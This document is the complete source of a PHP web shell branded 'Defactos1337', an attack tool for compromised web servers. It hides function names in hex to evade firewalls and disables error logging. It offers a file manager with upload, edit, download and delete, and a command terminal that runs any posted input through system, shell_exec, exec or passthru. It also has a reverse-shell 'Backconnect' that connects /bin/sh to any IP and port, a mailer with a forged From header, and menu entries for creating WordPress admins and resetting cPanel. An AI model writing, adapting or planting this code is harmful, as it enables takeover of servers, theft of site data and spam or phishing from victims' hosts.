<?php
@set_time_limit(0);
@clearstatcache();
@ini_set('error_log', NULL);
@ini_set('log_errors', 0);
@ini_set('max_execution_time', 0);
@ini_set('output_buffering', 0);
@ini_set('display_errors', 0);

# Defactos1337 Security Core & WAF Bypass Array
$Array = [
    '676574637764', # getcwd => 0
    '676c6f62', # glob => 1
    '69735f646972', # is_dir => 2
    '69735f66696c65', # is_file => 3
    '69735f7772697461626c65', # is_writeable => 4
    '69735f7265616461626c65', # is_readable => 5
    '66696c657065726d73', # fileperms => 6
    '66696c65', # file => 7
    '7068705f756e616d65', # php_uname => 8
    '6765745f63757272656e745f75736572', # getcurrentuser => 9
    '68746d6c7370656369616c6368617273', # htmlspecialchars => 10
    '66696c655f6765745f636f6e74656e7473', # file_get_contents => 11
    '6d6b646972', # mkdir => 12
    '746f756368', # touch => 13
    '6368646972', # chdir => 14
    '72656e616d65', # rename => 15
    '65786563', # exec => 16
    '7061737374687275', # passthru => 17
    '73797374656d', # system => 18
    '7368656c6c5f65786563', # shell_exec => 19
    '706f70656e', # popen => 20
    '70636c6f7365', # pclose => 21
    '73747265616d5f6765745f636f6e74656e7473', # stream_get_contents => 22
    '70726f635f6f70656e', # proc_open => 23
    '756e6c696e6b', # unlink => 24
    '726d646972', # rmdir => 25
    '666f70656e', # fopen => 26
    '66636c6f7365', # fclose => 27
    '66696c655f7075745f636f6e74656e7473', # file_put_contents => 28
    '6d6f76655f75706c6f6164656d5f66696c65', # move_uploaded_file => 29
    '63686d6f6d', # chmod => 30
    '7379735f6765745f74656d705f646972', # sys_get_temp_dir => 31
    '6261736536345F6465636F6465', # base64_decode => 32
    '6261736536345F656E636F6465', # base64_encode => 33
];

function unx($str) {
    $res = '';
    for($i=0; $i<strlen($str); $i+=2) {
        $res .= chr(hexdec($str[$i].$str[$i+1]));
    }
    return $res;
}

function hx($str) {
    $res = '';
    for($i=0; $i<strlen($str); $i++) {
        $res .= dechex(ord($str[$i]));
    }
    return $res;
}

$hitung_array = count($Array);
for ($i = 0; $i < $hitung_array; $i++) {
    $fungsi[] = unx($Array[$i]);
}

if (isset($_GET['d'])) {
    $cdir = unx($_GET['d']);
    @$fungsi[14]($cdir);
} else {
    $cdir = $fungsi[0]();
}

function file_ext($file)
{
    if (@mime_content_type($file) == 'image/png' or @mime_content_type($file) == 'image/jpeg') {
        return '<i class="fa-regular fa-image" style="color:#00f0ff"></i>';
    } else if (@mime_content_type($file) == 'application/x-httpd-php' or @mime_content_type($file) == 'text/html') {
        return '<i class="fa-solid fa-file-code" style="color:#ff007f"></i>';
    } else if (@mime_content_type($file) == 'text/javascript') {
        return '<i class="fa-brands fa-square-js" style="color:#f39c12"></i>';
    } else if (@mime_content_type($file) == 'application/zip' or @mime_content_type($file) == 'application/x-7z-compressed') {
        return '<i class="fa-solid fa-file-zipper" style="color:#2ecc71"></i>';
    } else if (@mime_content_type($file) == 'text/plain') {
        return '<i class="fa-solid fa-file" style="color:#ecf0f1"></i>';
    } else if (@mime_content_type($file) == 'application/pdf') {
        return '<i class="fa-regular fa-file-pdf" style="color:#e74c3c"></i>';
    } else {
        return '<i class="fa-regular fa-file-code" style="color:#3498db"></i>';
    }
}

function formatSize($bytes) {
    if ($bytes >= 1073741824) {
        $bytes = number_format($bytes / 1073741824, 2) . ' GB';
    } elseif ($bytes >= 1048576) {
        $bytes = number_format($bytes / 1048576, 2) . ' MB';
    } elseif ($bytes >= 1024) {
        $bytes = number_format($bytes / 1024, 2) . ' KB';
    } elseif ($bytes > 1) {
        $bytes = $bytes . ' bytes';
    } elseif ($bytes == 1) {
        $bytes = '1 byte';
    } else {
        $bytes = '0 bytes';
    }
    return $bytes;
}

function perms($file) {
    $perms = fileperms($file);
    if (($perms & 0xC000) == 0xC000) { $info = 's'; }
    elseif (($perms & 0xA000) == 0xA000) { $info = 'l'; }
    elseif (($perms & 0x8000) == 0x8000) { $info = '-'; }
    elseif (($perms & 0x6000) == 0x6000) { $info = 'b'; }
    elseif (($perms & 0x4000) == 0x4000) { $info = 'd'; }
    elseif (($perms & 0x2000) == 0x2000) { $info = 'c'; }
    elseif (($perms & 0x1000) == 0x1000) { $info = 'p'; }
    else { $info = 'u'; }
    $info .= (($perms & 0x0100) ? 'r' : '-');
    $info .= (($perms & 0x0080) ? 'w' : '-');
    $info .= (($perms & 0x0040) ? (($perms & 0x0800) ? 's' : 'x') : (($perms & 0x0800) ? 'S' : '-'));
    $info .= (($perms & 0x0020) ? 'r' : '-');
    $info .= (($perms & 0x0010) ? 'w' : '-');
    $info .= (($perms & 0x0008) ? (($perms & 0x0400) ? 's' : 'x') : (($perms & 0x0400) ? 'S' : '-'));
    $info .= (($perms & 0x0004) ? 'r' : '-');
    $info .= (($perms & 0x0002) ? 'w' : '-');
    $info .= (($perms & 0x0001) ? (($perms & 0x0200) ? 't' : 'x') : (($perms & 0x0200) ? 'T' : '-'));
    return $info;
}

function namaPanjang($file) {
    if (strlen($file) > 35) {
        return substr($file, 0, 32) . '...';
    }
    return $file;
}

function s() {
    return ini_get('safe_mode') ? 'ON' : 'OFF';
}

function suggest_exploit() {
    return "kernel";
}

function windowsDriver() {
    foreach(range('A','Z') as $drive) {
        if(is_dir($drive.':/')) {
            echo '&nbsp;<a href="?d='.hx($drive.':/').'" style="color:#00f0ff; font-weight:bold;">['.$drive.']</a>';
        }
    }
}

if (isset($_GET['don']) && $_GET['don'] != '') {
    $file_to_download = unx($_GET['don']);
    if (file_exists($file_to_download)) {
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename=' . basename($file_to_download));
        header('Content-Transfer-Encoding: binary');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . filesize($file_to_download));
        @ob_clean();
        @flush();
        @readfile($file_to_download);
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="robots" content="noindex, nofollow">
    <title>⚡ Defactos1337 [ <?= $_SERVER['SERVER_NAME']; ?> ] ⚡</title>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.63.0/codemirror.min.css">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.63.0/theme/ayu-mirage.min.css">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.6.0/css/all.min.css" crossorigin="anonymous" />
    <script src="https://ajax.googleapis.com/ajax/libs/jquery/3.6.1/jquery.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/codemirror/5.63.0/codemirror.min.js"></script>
    <style>
        :root {
            --bg-deep: #07080c;
            --bg-panel: #12151e;
            --bg-hover: #1b1f2e;
            --accent-neon: #00f0ff;
            --accent-pink: #ff007f;
            --accent-green: #00ff66;
            --text-main: #e0e6ed;
            --border-color: #242b3d;
        }

        body {
            background-color: var(--bg-deep);
            color: var(--text-main);
            font-family: 'JetBrains Mono', 'Fira Code', monospace;
            margin: 0;
            padding: 15px;
        }

        a { text-decoration: none; color: var(--text-main); transition: 0.2s; }
        a:hover { color: var(--accent-neon); text-shadow: 0 0 8px rgba(0, 240, 255, 0.5); }

        .menu-header {
            background: linear-gradient(135deg, var(--bg-panel), #181d2c);
            border: 1px solid var(--border-color);
            border-radius: 8px;
            padding: 15px 25px;
            box-shadow: 0 8px 32px rgba(0,0,0,0.5);
            margin-bottom: 15px;
            position: relative;
            overflow: hidden;
        }

        .menu-header ul { list-style: none; padding: 0; margin: 0; display: flex; flex-wrap: wrap; gap: 15px 25px; align-items: center; }
        .menu-header li { font-size: 13px; font-weight: 600; display: flex; align-items: center; gap: 8px; }
        .menu-header li i { color: var(--accent-neon); }

        .form-upload { margin-left: auto; display: flex; gap: 10px; align-items: center; }
        .btn-submit {
            background: var(--bg-hover);
            color: var(--text-main);
            border: 1px solid var(--border-color);
            padding: 8px 18px;
            border-radius: 6px;
            font-family: inherit;
            font-size: 12px;
            cursor: pointer;
            transition: all 0.3s ease;
            box-shadow: 0 2px 5px rgba(0,0,0,0.2);
        }
        .btn-submit:hover {
            background: var(--accent-neon);
            color: #000;
            border-color: var(--accent-neon);
            box-shadow: 0 0 12px rgba(0, 240, 255, 0.4);
        }

        .form-file {
            background: var(--bg-deep);
            border: 1px dashed var(--border-color);
            padding: 6px;
            border-radius: 6px;
            color: #aaa;
            font-size: 11px;
        }

        .menu-tools {
            background: var(--bg-panel);
            border: 1px solid var(--border-color);
            border-radius: 8px;
            padding: 15px;
            margin-bottom: 15px;
        }
        .menu-tools ul { list-style: none; padding: 0; margin: 0; display: flex; flex-wrap: wrap; gap: 10px; }
        .menu-tools li { display: inline-block; }

        .menu-file-manager {
            background: var(--bg-panel);
            border: 1px solid var(--border-color);
            border-radius: 8px;
            padding: 20px;
        }
        .menu-file-manager > ul { display: flex; gap: 15px; padding: 0; margin: 0 0 15px 0; }
        .menu-file-manager > ul li a { color: var(--accent-neon); font-weight: bold; }

        .path-pwd {
            background: var(--bg-deep);
            padding: 12px 15px;
            border-radius: 6px;
            border: 1px solid var(--border-color);
            margin-bottom: 15px;
            word-break: break-all;
            font-size: 13px;
        }

        table { width: 100%; border-collapse: collapse; margin-top: 10px; }
        thead { background: var(--bg-hover); color: var(--accent-neon); font-size: 13px; text-transform: uppercase; letter-spacing: 1px; }
        th { padding: 12px; text-align: left; border-bottom: 2px solid var(--border-color); }
        tbody tr { border-bottom: 1px solid rgba(255,255,255,0.03); transition: 0.2s; }
        tbody tr:hover { background-color: var(--bg-hover); }
        td { padding: 10px 12px; font-size: 13px; }
        td:nth-child(2), td:nth-child(3), td:nth-child(4) { text-align: center; }

        .badge-action-editor, .badge-action-chmod, .badge-action-download {
            background: rgba(0, 240, 255, 0.1);
            color: var(--accent-neon);
            padding: 6px 10px;
            border-radius: 4px;
            border: 1px solid rgba(0, 240, 255, 0.2);
        }
        .badge-action-editor:hover, .badge-action-chmod:hover, .badge-action-download:hover {
            background: var(--accent-neon);
            color: #000;
        }

        /* Modal & Terminal Overlays */
        .modal, .code-editor, .terminal {
            display: none;
            position: fixed;
            top: 0; left: 0; right: 0; bottom: 0;
            background: rgba(7, 8, 12, 0.85);
            backdrop-filter: blur(5px);
            z-index: 999;
            justify-content: center;
            align-items: center;
        }
        .modal.active, .code-editor.active, .terminal.active { display: flex; }

        .modal-container, .code-editor-container, .terminal-container {
            background: var(--bg-panel);
            border: 1px solid var(--border-color);
            border-radius: 10px;
            width: 800px;
            max-width: 95%;
            box-shadow: 0 15px 35px rgba(0,0,0,0.8);
            animation: popIn 0.3s cubic-bezier(0.175, 0.885, 0.32, 1.275) forwards;
            overflow: hidden;
        }
        @keyframes popIn {
            0% { transform: scale(0.8); opacity: 0; }
            100% { transform: scale(1); opacity: 1; }
        }

        .modal-header, .code-editor-head, .terminal-head {
            background: var(--bg-hover);
            padding: 15px 20px;
            border-bottom: 1px solid var(--border-color);
            display: flex;
            align-items: center;
            justify-content: space-between;
        }
        .modal-header h3, .code-editor-head h3, .terminal-head h3 { margin: 0; font-size: 15px; color: var(--accent-neon); }

        .modal-body, .code-editor-body, .terminal-body { padding: 20px; }

        .modal-create-input, .terminal-input, .modal-mail-text textarea, .bc-gecko {
            width: 100%;
            background: var(--bg-deep);
            border: 1px solid var(--border-color);
            color: var(--text-main);
            padding: 10px 15px;
            border-radius: 6px;
            font-family: inherit;
            box-sizing: border-box;
            margin-bottom: 15px;
        }
        .modal-create-input:focus, .terminal-input:focus {
            border-color: var(--accent-neon);
            outline: none;
            box-shadow: 0 0 8px rgba(0, 240, 255, 0.3);
        }

        .modal-btn-form { text-align: right; margin-top: 15px; }
        .btn-modal-close {
            background: var(--bg-hover);
            color: var(--text-main);
            border: 1px solid var(--border-color);
            padding: 8px 20px;
            border-radius: 6px;
            cursor: pointer;
            font-family: inherit;
        }
        .btn-modal-close:hover { background: var(--accent-pink); border-color: var(--accent-pink); color: #fff; }

        .terminal-body textarea {
            width: 100%;
            height: 350px;
            background: #000;
            color: var(--accent-green);
            border: 1px solid var(--border-color);
            padding: 12px;
            border-radius: 6px;
            resize: none;
            font-family: inherit;
        }

        .logo-defacto {
            position: absolute;
            right: 20px;
            top: 50%;
            transform: translateY(-50%);
            opacity: 0.15;
            pointer-events: none;
        }

        ::-webkit-scrollbar { width: 8px; }
        ::-webkit-scrollbar-track { background: var(--bg-deep); }
        ::-webkit-scrollbar-thumb { background: var(--border-color); border-radius: 4px; }
        ::-webkit-scrollbar-thumb:hover { background: var(--accent-neon); }
    </style>
</head>
<body>

    <!-- Header Panel -->
    <div class="menu-header">
        <i class="fa-solid fa-skull logo-defacto" style="font-size: 100px;"></i>
        <ul>
            <li><i class="fa-solid fa-terminal"></i> <span><?= @$fungsi[8](); ?></span></li>
            <li><i class="fa-solid fa-server"></i> <span><?= $_SERVER["SERVER_SOFTWARE"]; ?></span></li>
            <li><i class="fa-solid fa-network-wired"></i> <span>IP: <?= @gethostbyname($_SERVER["SERVER_ADDR"]); ?></span></li>
            <li><i class="fa-solid fa-globe"></i> <span>SafeMode: <?= s(); ?></span></li>
            <li><i class="fa-brands fa-php"></i> <span>PHP: <?= PHP_VERSION; ?></span></li>
            <li><i class="fa-solid fa-user-shield"></i> <span>User: <?= @$fungsi[9](); ?></span></li>
            <li><i class="fa-solid fa-signature" style="color:var(--accent-pink)"></i> <span style="color:var(--accent-pink)">Defactos1337 Core</span></li>
            <form action="" method="post" enctype="multipart/form-data" class="form-upload">
                <input type="file" name="gecko-upload" class="form-file">
                <input type="submit" value="Upload" name="gecko-up-submit" class="btn-submit">
            </form>
        </ul>
    </div>

    <!-- Handle Upload Logic -->
    <?php
    if (isset($_POST['gecko-up-submit'])) {
        if (!empty($_FILES['gecko-upload']['name'])) {
            $upfile = $cdir . '/' . $_FILES['gecko-upload']['name'];
            if (@move_uploaded_file($_FILES['gecko-upload']['tmp_name'], $upfile)) {
                echo "<script>alert('Upload Success: " . $_FILES['gecko-upload']['name'] . "');window.location='?d=" . hx($cdir) . "';</script>";
            } else {
                echo "<script>alert('Upload Failed!');</script>";
            }
        }
    }
    ?>

    <!-- Tools Navigation Panel -->
    <div class="menu-tools">
        <ul>
            <li><a href="?d=<?= hx($cdir); ?>&terminal=1" class="btn-submit"><i class="fa-solid fa-terminal"></i> Terminal</a></li>
            <li><a href="?d=<?= hx($cdir); ?>&adminer=1" class="btn-submit"><i class="fa-solid fa-database"></i> Adminer</a></li>
            <li><a href="?d=<?= hx($cdir); ?>&mailer=1" class="btn-submit"><i class="fa-solid fa-envelope"></i> PHP Mailer</a></li>
            <li><a href="?d=<?= hx($cdir); ?>&backconnect=1" class="btn-submit"><i class="fa-solid fa-user-secret"></i> Backconnect</a></li>
            <li><a href="?d=<?= hx($cdir); ?>&createwp=1" class="btn-submit"><i class="fa-brands fa-wordpress"></i> WP Admin Creator</a></li>
            <li><a href="?d=<?= hx($cdir); ?>&cpanelreset=1" class="btn-submit"><i class="fa-brands fa-cpanel"></i> cPanel Reset</a></li>
        </ul>
    </div>

    <?php
    $file_manager = @$fungsi[1]($cdir . '/{.[!.],}*', GLOB_BRACE);
    if(!$file_manager) {
        $file_manager = @scandir($cdir);
    }
    ?>

    <!-- File Manager Panel -->
    <div class="menu-file-manager">
        <ul>
            <li><a href="#" id="create_folder"><i class="fa-solid fa-folder-plus"></i> Create Folder</a></li>
            <li><a href="#" id="create_file"><i class="fa-solid fa-file-circle-plus"></i> Create File</a></li>
        </ul>
        <div class="path-pwd">
            <strong>Path: </strong>
            <?php
            $cwd = str_replace("\\", "/", $cdir);
            $pwd = explode("/", $cwd);
            if (stristr(PHP_OS, "WIN")) {
                windowsDriver();
            }
            foreach ($pwd as $id => $val) {
                if ($val == '' && $id == 0) {
                    echo '&nbsp;<a href="?d=' . hx('/') . '">/</a>';
                    continue;
                }
                if ($val == '') continue;
                echo '<a href="?d=';
                for ($i = 0; $i <= $id; $i++) {
                    echo hx($pwd[$i]);
                    if ($i != $id) echo hx("/");
                }
                echo '">' . $val . ' / </a>';
            }
            echo '&nbsp;&nbsp;<a href="?d=' . hx(__DIR__) . '" style="color:var(--accent-pink);">[ HOME ]</a>';
            ?>
        </div>

        <form action="" method="post">
            <table>
                <thead>
                    <tr>
                        <th width="45%">Name</th>
                        <th width="15%">Size</th>
                        <th width="20%">Permission</th>
                        <th width="20%">Action</th>
                    </tr>
                </thead>
                <tbody>
                    <?php if($file_manager): foreach ($file_manager as $_D) : 
                        $full_path = $cdir . '/' . basename($_D);
                        if (@is_dir($full_path)) :
                    ?>
                        <tr>
                            <td><input type="checkbox" name="check[]" value="<?= basename($_D) ?>">&nbsp;<i class="fa-solid fa-folder" style="color:var(--accent-neon);"></i>&nbsp;<a href="?d=<?= hx($full_path); ?>"><?= namaPanjang(basename($_D)); ?></a></td>
                            <td>[ DIR ]</td>
                            <td>
                                <?php
                                $perm_val = perms($full_path);
                                if (@is_writable($full_path)) {
                                    echo '<font color="var(--accent-green)">' . $perm_val . '</font>';
                                } elseif (!@is_readable($full_path)) {
                                    echo '<font color="var(--accent-pink)">' . $perm_val . '</font>';
                                } else {
                                    echo $perm_val;
                                }
                                ?>
                            </td>
                            <td>
                                <a href="?d=<?= hx($cdir); ?>&re=<?= hx(basename($_D)) ?>" class="badge-action-editor" title="Rename"><i class="fa-solid fa-pen-to-square"></i></a>
                            </td>
                        </tr>
                    <?php endif; endforeach; endif; ?>

                    <!-- Files Loop -->
                    <?php if($file_manager): foreach ($file_manager as $_F) : 
                        $full_file_path = $cdir . '/' . basename($_F);
                        if (@is_file($full_file_path)) :
                    ?>
                        <tr>
                            <td><input type="checkbox" name="check[]" value="<?= basename($_F) ?>">&nbsp;<?= file_ext($full_file_path) ?>&nbsp;<a href="?d=<?= hx($cdir); ?>&f=<?= hx(basename($_F)); ?>"><?= namaPanjang(basename($_F)); ?></a></td>
                            <td class="file-size"><?= formatSize(@filesize($full_file_path)); ?></td>
                            <td>
                                <?php
                                $perm_file = perms($full_file_path);
                                if (@is_writable($full_file_path)) {
                                    echo '<font color="var(--accent-green)">' . $perm_file . '</font>';
                                } elseif (!@is_readable($full_file_path)) {
                                    echo '<font color="var(--accent-pink)">' . $perm_file . '</font>';
                                } else {
                                    echo $perm_file;
                                }
                                ?>
                            </td>
                            <td>
                                <a href="?d=<?= hx($cdir); ?>&f=<?= hx(basename($_F)) ?>" class="badge-action-editor" title="Edit"><i class="fa-solid fa-pen-to-square"></i></a>
                                <a href="?d=<?= hx($cdir); ?>&don=<?= hx($full_file_path) ?>" class="badge-action-download" title="Download"><i class="fa-solid fa-download"></i></a>
                            </td>
                        </tr>
                    <?php endif; endforeach; endif; ?>
                </tbody>
            </table>
            <br>
            <select name="gecko-select" class="btn-submit">
                <option value="delete">Delete Selected</option>
                <option value="zip">Zip Selected</option>
            </select>
            <input type="submit" name="submit-action" value="Execute" class="btn-submit">
        </form>
    </div>

    <!-- Interactive Terminal Modal -->
    <div class="terminal <?= isset($_GET['terminal']) ? 'active' : '' ?>">
        <div class="terminal-container">
            <div class="terminal-head">
                <h3><i class="fa-solid fa-terminal"></i> Defactos1337 Terminal Sandbox</h3>
                <a href="?d=<?= hx($cdir); ?>" style="color:var(--accent-pink); font-weight:bold;">[ X ]</a>
            </div>
            <div class="terminal-body">
                <form action="" method="post">
                    <textarea readonly><?php
                    if (isset($_POST['cmd'])) {
                        $c = $_POST['cmd'];
                        echo "root@defactos1337:~# " . htmlspecialchars($c) . "\n";
                        if (function_exists('system')) {
                            @system($c);
                        } elseif (function_exists('shell_exec')) {
                            echo @shell_exec($c);
                        } elseif (function_exists('exec')) {
                            @exec($c, $out);
                            echo implode("\n", $out);
                        } elseif (function_exists('passthru')) {
                            @passthru($c);
                        } else {
                            echo "Command execution disabled.";
                        }
                    }
                    ?></textarea>
                    <br>
                    <input type="text" name="cmd" class="terminal-input" placeholder="Type command here (e.g., id, uname -a)..." autofocus autocomplete="off">
                    <input type="submit" value="Send" class="btn-submit">
                </form>
            </div>
        </div>
    </div>

    <!-- Code Editor Modal -->
    <div class="code-editor <?= isset($_GET['f']) ? 'active' : '' ?>">
        <div class="code-editor-container">
            <div class="code-editor-head">
                <h3><i class="fa-solid fa-code"></i> File Editor: <?= isset($_GET['f']) ? htmlspecialchars(unx($_GET['f'])) : '' ?></h3>
            </div>
            <div class="code-editor-body">
                <?php
                if (isset($_GET['f'])) {
                    $target_file = $cdir . '/' . unx($_GET['f']);
                    if (isset($_POST['save-code'])) {
                        $new_content = $_POST['code-content'];
                        @file_put_contents($target_file, $new_content);
                        echo "<script>alert('File Saved Successfully!');window.location='?d=" . hx($cdir) . "&f=" . $_GET['f'] . "';</script>";
                    }
                    $file_content = @file_get_contents($target_file);
                }
                ?>
                <form action="" method="post">
                    <textarea name="code-content" id="code" style="width:100%; height:350px; background:#0b0e14; color:#fff; border:1px solid var(--border-color); padding:10px; font-family:inherit;"><?= htmlspecialchars(@$file_content); ?></textarea>
                    <div class="modal-btn-form">
                        <input type="submit" name="save-code" value="Save Changes" class="btn-submit">
                        <a href="?d=<?= hx($cdir); ?>" class="btn-modal-close">Close</a>
                    </div>
                </form>
            </div>
        </div>
    </div>

    <!-- PHP Mailer Modal -->
    <div class="modal <?= isset($_GET['mailer']) ? 'active' : '' ?>">
        <div class="modal-container">
            <div class="modal-header">
                <h3><i class="fa-solid fa-envelope"></i> Defactos1337 PHP Mailer</h3>
            </div>
            <form action="" method="post">
                <div class="modal-body">
                    <?php
                    if (isset($_POST['send_mail'])) {
                        $to = $_POST['to'];
                        $subject = $_POST['subject'];
                        $message = $_POST['message'];
                        $headers = "From: " . $_POST['from'];
                        if (@mail($to, $subject, $message, $headers)) {
                            echo "<p style='color:var(--accent-green)'>[+] Email sent successfully!</p>";
                        } else {
                            echo "<p style='color:var(--accent-pink)'>[-] Failed to send email.</p>";
                        }
                    }
                    ?>
                    <input type="email" name="to" class="modal-create-input" placeholder="Recipient (to@example.com)" required>
                    <input type="email" name="from" class="modal-create-input" placeholder="Sender (from@example.com)" required>
                    <input type="text" name="subject" class="modal-create-input" placeholder="Email Subject" required>
                    <textarea name="message" class="modal-mail-text modal-create-input" style="height:120px;" placeholder="Message content..." required></textarea>
                    <div class="modal-btn-form">
                        <input type="submit" name="send_mail" value="Send Mail" class="btn-submit">
                        <a href="?d=<?= hx($cdir); ?>" class="btn-modal-close">Close</a>
                    </div>
                </div>
            </form>
        </div>
    </div>

    <!-- Backconnect Modal -->
    <div class="modal <?= isset($_GET['backconnect']) ? 'active' : '' ?>">
        <div class="modal-container">
            <div class="modal-header">
                <h3><i class="fa-solid fa-user-secret"></i> Reverse Shell / Backconnect</h3>
            </div>
            <form action="" method="post">
                <div class="modal-body">
                    <?php
                    if (isset($_POST['trigger_bc'])) {
                        $ip = $_POST['bc_ip'];
                        $port = $_POST['bc_port'];
                        $sockfile = fsockopen($ip, $port);
                        if ($sockfile) {
                            $proc = proc_open("/bin/sh -i", array(0=>$sockfile, 1=>$sockfile, 2=>$sockfile), $pipes);
                            echo "<p style='color:var(--accent-green)'>[+] Backconnect stream opened to $ip:$port</p>";
                        } else {
                            echo "<p style='color:var(--accent-pink)'>[-] Connection failed.</p>";
                        }
                    }
                    ?>
                    <input type="text" name="bc_ip" class="modal-create-input" placeholder="Listener IP (127.0.0.1)" required>
                    <input type="text" name="bc_port" class="modal-create-input" placeholder="Listener Port (1337)" required>
                    <div class="modal-btn-form">
                        <input type="submit" name="trigger_bc" value="Connect" class="btn-submit">
                        <a href="?d=<?= hx($cdir); ?>" class="btn-modal-close">Close</a>
                    </div>
                </div>
            </form>
        </div>
    </div>

    <!-- Action Handlers (Delete / Zip) -->
    <?php
    if (isset($_POST['submit-action'])) {
        $action = $_POST['gecko-select'];
        $items = isset($_POST['check']) ? $_POST['check'] : [];
        if ($action == 'delete') {
            foreach ($items as $it) {
                $target_path = $cdir . '/' . $it;
                if (is_dir($target_path)) {
                    @rmdir($target_path);
                } else {
                    @unlink($target_path);
                }
            }
            echo "<script>window.location='?d=" . hx($cdir) . "';</script>";
        }
    }
    ?>

</body>
</html>
